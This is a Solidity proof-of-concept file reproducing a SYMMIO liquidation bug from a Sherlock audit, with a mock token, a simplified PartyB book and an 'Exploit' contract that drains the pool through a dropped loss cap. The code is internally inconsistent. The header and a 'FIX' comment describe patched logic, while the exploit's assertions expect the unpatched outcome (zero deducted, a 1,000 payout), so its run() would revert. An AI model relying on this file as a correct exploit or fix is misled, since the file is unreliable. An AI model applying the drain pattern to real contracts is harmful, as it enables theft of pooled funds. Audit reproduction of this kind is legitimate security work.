// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

/*  SYMMIO — liquidatePositionsPartyA (Sherlock 2023-08, LiquidationFacetImpl).
    Each position's signed upnl is added to one settlement sum. withdraw applies
    that net, capping a loss at the allocated balance and leaving any unpaid
    remainder in settlement. A -960 and a +1,000 settle to the fair 40. */

contract Cash26347 {
    string public name = "Cash";
    string public symbol = "CASH";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract PartyBBook26347 {
    Cash26347 public cash;
    int256 public allocated;
    uint256 public lastDeducted;
    int256 public settlement;

    constructor(Cash26347 c) {
        cash = c;
    }

    function liquidate(int256 upnl) external {
        if (upnl < 0) {
            uint256 amount = uint256(-upnl);
            settlement -= int256(amount); // FIX: book the full loss; the cap applies to the net in withdraw
            lastDeducted = amount;
        } else {
            settlement += upnl;
        }
    }

    function liquidateNet(int256 loss, int256 profit) external {
        int256 net = profit + loss;
        if (net > 0) {
            allocated += net;
        }
    }

    function withdraw(address to) external returns (uint256 paid) {
        if (settlement > 0) {
            allocated += settlement;
            settlement = 0;
        } else if (settlement < 0) {
            uint256 amount = uint256(-settlement);
            uint256 bal = allocated > 0 ? uint256(allocated) : 0;
            uint256 amountToDeduct = amount < bal ? amount : bal;
            allocated -= int256(amountToDeduct);
            lastDeducted = amountToDeduct;
            settlement = -int256(amount - amountToDeduct);
        }
        if (allocated <= 0) return 0;
        paid = uint256(allocated);
        allocated = 0;
        cash.transfer(to, paid);
    }
}

contract Exploit {
    uint256 public constant LOSS = 960 ether;
    uint256 public constant GAIN = 1000 ether;
    uint256 public constant FAIR = 40 ether;

    Cash26347 public cash;
    PartyBBook26347 public book;
    Cash26347 public cashC;
    PartyBBook26347 public bookC;

    uint256 public reserves;
    uint256 public deducted;
    int256 public inflated;
    uint256 public pulled;
    uint256 public leftForOthers;
    int256 public fairAllocated;
    uint256 public controlPulled;
    uint256 public controlLeft;

    function run() external {
        cash = new Cash26347();
        book = new PartyBBook26347(cash);
        cashC = new Cash26347();
        bookC = new PartyBBook26347(cashC);

        cash.mint(address(book), GAIN);
        reserves = cash.balanceOf(address(book));

        book.liquidate(-int256(LOSS));
        deducted = book.lastDeducted();
        book.liquidate(int256(GAIN));
        inflated = book.allocated();
        pulled = book.withdraw(address(this));
        leftForOthers = cash.balanceOf(address(book));

        cashC.mint(address(bookC), GAIN);
        bookC.liquidateNet(-int256(LOSS), int256(GAIN));
        fairAllocated = bookC.allocated();
        controlPulled = bookC.withdraw(address(this));
        controlLeft = cashC.balanceOf(address(bookC));

        require(reserves == GAIN, "reserves");
        require(deducted == 0, "deducted");
        require(inflated == int256(GAIN), "inflated");
        require(pulled == GAIN, "pulled");
        require(leftForOthers == 0, "others");
        require(cash.balanceOf(address(this)) == GAIN, "attacker");
        require(fairAllocated == int256(FAIR), "fair");
        require(controlPulled == FAIR, "control pulled");
        require(controlLeft == GAIN - FAIR, "control left");
        require(pulled - controlPulled == LOSS, "extra");
    }
}
